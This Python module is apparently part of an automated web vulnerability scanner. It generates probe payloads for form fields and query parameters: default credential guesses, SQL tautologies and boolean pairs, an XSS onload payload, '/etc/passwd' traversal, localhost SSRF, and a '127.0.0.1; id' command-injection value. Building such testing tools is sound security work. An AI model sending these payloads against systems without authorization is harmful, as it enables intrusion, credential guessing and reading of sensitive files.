"""Form/query payload variant generation for the adaptive planner.

Given a discovered form (or a URL's query parameters), these helpers produce a small,
deduplicated set of ``(rationale, payload)`` probes — reflection markers, default
credentials, SQLi/XSS/LFI/SSRF/command-injection reachability probes — scoped by the
instruction tags. Pure functions with no planner state, extracted from
``AdaptivePlannerSelfCorrection`` so the planner core stays focused on orchestration.
"""

from __future__ import annotations

import json
from typing import Any
from urllib.parse import parse_qsl, urlparse


def field_names(form: dict[str, Any]) -> list[str]:
    return [str(field) for field in form.get("fields", []) if isinstance(field, str) and str(field).strip()]


def baseline_value_for_field(field: str) -> str:
    lowered = field.lower()
    if "pass" in lowered:
        return "admin"
    if any(token in lowered for token in ("user", "login", "email", "account")):
        return "admin"
    if lowered in {"id", "uid", "idx", "no", "num", "page"} or lowered.endswith("_id"):
        return "1"
    if any(token in lowered for token in ("url", "uri", "next", "redirect", "return", "callback")):
        return "http://127.0.0.1/"
    if any(token in lowered for token in ("file", "path", "page", "template")):
        return "index"
    if any(token in lowered for token in ("host", "ip", "domain")):
        return "127.0.0.1"
    return "sage"


def form_payload_variants(
    form: dict[str, Any],
    tags: set[str],
    instruction: str,
) -> list[tuple[str, dict[str, str]]]:
    fields = field_names(form)
    if not fields:
        return []
    lowered_instruction = (instruction or "").lower()
    variants: list[tuple[str, dict[str, str]]] = []
    base = {field: baseline_value_for_field(field) for field in fields}
    low_fields = {field.lower(): field for field in fields}
    username_field = next(
        (field for field in fields if any(token in field.lower() for token in ("user", "login", "email", "account"))),
        "",
    )
    password_field = next((field for field in fields if "pass" in field.lower()), "")

    if any("pass" in field.lower() for field in fields) and any(
        token in " ".join(low_fields) for token in ("user", "login", "email", "account")
    ):
        variants.append(("single default credential probe", dict(base)))
        if username_field and password_field:
            for username, password in (("guest", "guest"), ("test", "test"), ("user", "user")):
                credential_probe = dict(base)
                credential_probe[username_field] = username
                credential_probe[password_field] = password
                variants.append((f"default credential probe {username}/{password}", credential_probe))

    searchable = [field for field in fields if any(token in field.lower() for token in ("q", "query", "search", "keyword", "name", "title", "content", "comment", "msg"))]
    identifier = [field for field in fields if field.lower() in {"id", "uid", "idx", "no", "num"} or field.lower().endswith("_id")]
    fileish = [field for field in fields if any(token in field.lower() for token in ("file", "path", "page", "template", "view"))]
    urlish = [field for field in fields if any(token in field.lower() for token in ("url", "uri", "next", "redirect", "return", "callback", "host", "ip", "domain"))]
    commandish = [field for field in fields if any(token in field.lower() for token in ("cmd", "command", "host", "ip", "domain", "ping"))]

    if searchable:
        reflected = dict(base)
        reflected[searchable[0]] = "SAGE_REFLECT_7x7"
        variants.append(("reflection marker probe", reflected))
    if searchable or identifier or "sqli" in tags or "sql" in lowered_instruction:
        target_field = (identifier or searchable or fields)[0]
        payload = dict(base)
        payload[target_field] = "' OR '1'='1"
        variants.append(("SQL parser reachability probe", payload))
    if searchable or "xss" in tags:
        target_field = (searchable or fields)[0]
        payload = dict(base)
        payload[target_field] = "<svg/onload=alert(1)>"
        variants.append(("XSS reflection probe", payload))
    if fileish or "lfi" in lowered_instruction or "file" in lowered_instruction:
        target_field = (fileish or fields)[0]
        payload = dict(base)
        payload[target_field] = "../../../../etc/passwd"
        variants.append(("file read probe", payload))
    if urlish or "ssrf" in lowered_instruction or "redirect" in lowered_instruction:
        target_field = (urlish or fields)[0]
        payload = dict(base)
        payload[target_field] = "http://127.0.0.1:80/"
        variants.append(("SSRF/open-redirect probe", payload))
    if commandish or "command" in lowered_instruction or "rce" in lowered_instruction:
        target_field = (commandish or fields)[0]
        payload = dict(base)
        payload[target_field] = "127.0.0.1; id"
        variants.append(("command injection marker probe", payload))

    deduped: list[tuple[str, dict[str, str]]] = []
    seen: set[str] = set()
    for rationale, payload in variants:
        signature = json.dumps(payload, sort_keys=True, ensure_ascii=True)
        if signature in seen:
            continue
        seen.add(signature)
        deduped.append((rationale, payload))
    return deduped


def query_payload_variants(
    endpoint: str,
    tags: set[str],
    instruction: str,
) -> list[tuple[str, dict[str, str]]]:
    parsed = urlparse(endpoint)
    params = [key for key, _ in parse_qsl(parsed.query, keep_blank_values=True)]
    if not params:
        return []
    pseudo_form = {"fields": params}
    return form_payload_variants(pseudo_form, tags=tags, instruction=instruction)


# Unique benign token used to detect input reflection in differential probes.
DIFF_MARKER = "SAGE_DIFF_MARK7"


def differential_probe_params(endpoint: str) -> dict[str, Any] | None:
    """Build ``differential_probe`` step params for the first query parameter of ``endpoint``.

    Produces a baseline value plus crafted payloads (SQLi quote/tautology, reflection marker)
    and a boolean oracle pair, so the diff engine can score access-control, SQLi, boolean
    injection and reflection differences. Returns ``None`` if the endpoint has no query
    parameters to target.
    """
    parsed = urlparse(endpoint)
    params = parse_qsl(parsed.query, keep_blank_values=True)
    if not params:
        return None
    name, value = params[0]
    base_value = value or "1"
    return {
        "method": "GET",
        "url": f"{parsed.scheme}://{parsed.netloc}{parsed.path}",
        "param": name,
        "location": "query",
        "baseline_value": base_value,
        "payloads": [
            f"{base_value}'",
            f"{base_value} OR '1'='1",
            "../../../../../../../../etc/passwd",
            DIFF_MARKER,
        ],
        "boolean": {"true": f"{base_value} AND 1=1", "false": f"{base_value} AND 1=2"},
        "marker": DIFF_MARKER,
    }
